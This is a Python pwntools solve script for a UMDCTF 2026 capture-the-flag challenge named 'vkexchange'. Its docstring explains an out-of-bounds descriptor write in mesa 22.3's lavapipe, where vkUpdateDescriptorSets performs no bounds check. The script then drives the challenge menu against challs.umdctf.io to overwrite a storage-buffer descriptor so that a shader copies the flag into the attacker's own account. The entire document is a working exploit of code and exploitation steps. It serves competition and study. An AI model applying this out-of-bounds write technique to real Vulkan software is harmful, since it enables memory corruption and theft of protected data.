#!/usr/bin/env python3
"""
vkexchange solve — UMDCTF 2026

Bug: menu_quote_position calls vkUpdateDescriptorSets on quote_book with an
attacker-controlled dstArrayElement (price_index, 32768..300000) against a
binding whose descriptorCount=1. Vulkan validation is disabled. lavapipe's
lvp_UpdateDescriptorSets (mesa 22.3 / debian bookworm) writes a full
`struct lvp_descriptor` (32 bytes) at `set->descriptors[idx]` with no bounds
check. Because mesa 22.3 allocates descriptor sets via
`device->vk.alloc` — which the challenge wires to the static `host_arena`
static buffer — every descriptor set lives in one big contiguous arena.

Layout after `arm()` inside host_arena:
  [quote_book set (header + desc[0]=storage + desc[1]=inline)]
  [market[0] set (header + 32768 * 32-byte descriptors)]
  [settlement_book set (header + desc[0]=oracle + desc[1]=clearing)]

With `memo_bytes=4` on the single market, the distance from quote_book's
desc[0] to settlement's desc[1] (clearing SSBO descriptor) comes out to
exactly 32778 * 32 bytes. So `price_index = 32778` lands exactly on
settlement.desc[1], replacing the clearing SSBO pointer with whatever
account buffer we pass.

After the overwrite, `settle_market` runs the shader
`clearing[i] = oracle[i]` — which now writes the FLAG bytes into our own
account. `audit_account` reads them out as hex.
"""

from pwn import *
import sys, select, time, os, subprocess

HOST = 'challs.umdctf.io'
PORT = 30305

context.log_level = 'info'

def run(io):
    io.recvuntil(b'> ', timeout=45)

    # 1. open_account(4096)
    io.sendline(b'1')
    io.recvuntil(b'bytes: '); io.sendline(b'4096')
    io.recvuntil(b'account: 0')

    # 2. list_market(32768, 4)  — memo_bytes=4 is critical for alignment
    io.recvuntil(b'> '); io.sendline(b'4')
    io.recvuntil(b'outcome_slots: '); io.sendline(b'32768')
    io.recvuntil(b'memo_bytes: ');   io.sendline(b'4')
    io.recvuntil(b'market id: 0')

    # 3. arm
    io.recvuntil(b'> '); io.sendline(b'5')
    io.recvuntil(b'exchange open', timeout=45)

    # 4. OOB descriptor write — idx=32778 targets settlement.clearing
    io.recvuntil(b'> '); io.sendline(b'6')
    io.recvuntil(b'price_index: '); io.sendline(b'32778')
    io.recvuntil(b'account: ');     io.sendline(b'0')
    io.recvuntil(b'offset: ');      io.sendline(b'0')
    io.recvuntil(b'range: ');       io.sendline(b'4096')
    io.recvuntil(b'quoted')

    # 5. dispatch settlement for every flag word
    for w in range(64):
        io.recvuntil(b'> ')
        io.sendline(b'7')
        io.recvuntil(b'round: ')
        io.sendline(str(w).encode())
        r = io.recvuntil((b'bad round', b'settled'), timeout=10)
        if b'bad round' in r:
            break

    # 6. read the account
    io.recvuntil(b'> ')
    io.sendline(b'3')
    io.recvuntil(b'account: '); io.sendline(b'0')
    io.recvuntil(b'offset: ');  io.sendline(b'0')
    io.recvuntil(b'bytes: ');   io.sendline(b'256')
    line = io.recvline(timeout=5).strip()
    return bytes.fromhex(line.decode())

def main():
    io = remote(HOST, PORT, timeout=60)
    raw = run(io)
    io.close()
    log.info(f'raw: {raw[:64]!r}')
    if b'UMDCTF{' in raw:
        flag = raw[raw.find(b'UMDCTF{'):]
        flag = flag[:flag.find(b'}') + 1]
        log.success(f'FLAG: {flag.decode()}')
        open('flag.txt', 'wb').write(flag)
    else:
        log.failure('no flag in leak — try idx=32777 or memo=8')

if __name__ == '__main__':
    main()
